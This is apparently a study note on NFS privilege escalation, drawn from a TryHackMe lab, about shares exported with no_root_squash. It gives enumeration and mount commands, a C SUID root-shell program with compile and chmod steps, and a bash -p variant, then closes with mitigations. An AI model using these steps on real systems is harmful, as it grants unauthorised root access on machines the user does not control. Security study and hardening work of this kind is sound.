---
title: "NFS Privesc"
created: 2026-03-11
updated: 2026-12-24
type: concept
tags: [concept, linux, privesc]
---

NFS trusts the user and group IDs the client sends. To limit the damage, UID 0 is replaced with an anonymous user by default (**root squashing**). That covers UID 0 and GID 0 only. If an export has `no_root_squash`, root on your machine is also root on the share, and you can plant a SUID root binary there.

![Root on the attacking machine writes bash to the NFS share and sets the SUID bit. The server keeps UID 0 as the owner, so an ordinary user on the target gets root by running it](../../Attachments/figures/nfs-share-suid-binary.svg)

# Preconditions

- You have a shell on the target.
- An export is writable (`rw`), has `no_root_squash`, and allows your IP.
- The exported directory isn't mounted `nosuid` on the target.

On the target:

```bash
cat /etc/exports
```

```
/srv/share  192.0.2.0/24(rw,sync,no_root_squash,no_subtree_check)
```

| Option | Effect |
|--------|--------|
| `root_squash` (default) | UID and GID 0 become the anonymous user, 65534 unless `anonuid`/`anongid` say otherwise |
| `no_root_squash` | Client root stays root |
| `all_squash` | Every user becomes the anonymous user |
| `secure` (default) | Requests must come from a port below 1024. `insecure` lifts that |

From your machine, list what the server exports:

```bash
showmount -e TARGET_IP
```

Then mount the share **as root**:

```bash
mkdir /mnt/target
mount -t nfs -o rw,vers=3 TARGET_IP:/srv/share /mnt/target
```

# Exploitation

### Method 1: Compile a small SUID binary

```c
// rootsh.c
#include <stdlib.h>
#include <unistd.h>

int main(void)
{
    setgid(0);
    setuid(0);
    system("/bin/bash");
    return 0;
}
```

As root on your machine:

```bash
gcc -static rootsh.c -o /mnt/target/rootsh    # -static avoids a libc version mismatch
chmod +xs /mnt/target/rootsh
```

On the target:

```bash
/srv/share/rootsh
```

### Method 2: Reuse the target's bash

Copy bash on the **target**, so the version and libraries match:

```bash
cp /bin/bash /srv/share/bash
```

As root on your machine, change the owner first and the mode second, because `chown` clears the SUID bit:

```bash
chown root:root /mnt/target/bash
chmod +xs /mnt/target/bash
```

On the target. `-p` keeps the effective UID:

```bash
/srv/share/bash -p
```

# Mitigation

- Keep the default `root_squash`, and export to named hosts rather than `*`.
- Mount exported file systems with `nosuid` on the server.
- Use Kerberos (`sec=krb5`) where clients aren't trusted, so the client can't simply claim a UID. With the default `sec=sys`, someone who is root on an allowed client can still become any other user on the share, `no_root_squash` or not.

## Related Notes

- [[NFS]] — enumerating the service
- [[NFS Protocol]]
- [[SUID & SGID Files]]

## References

- [Linux manual: exports(5)](https://man7.org/linux/man-pages/man5/exports.5.html)
- Based on: TryHackMe, [*Linux PrivEsc*](https://tryhackme.com/room/linuxprivesc)
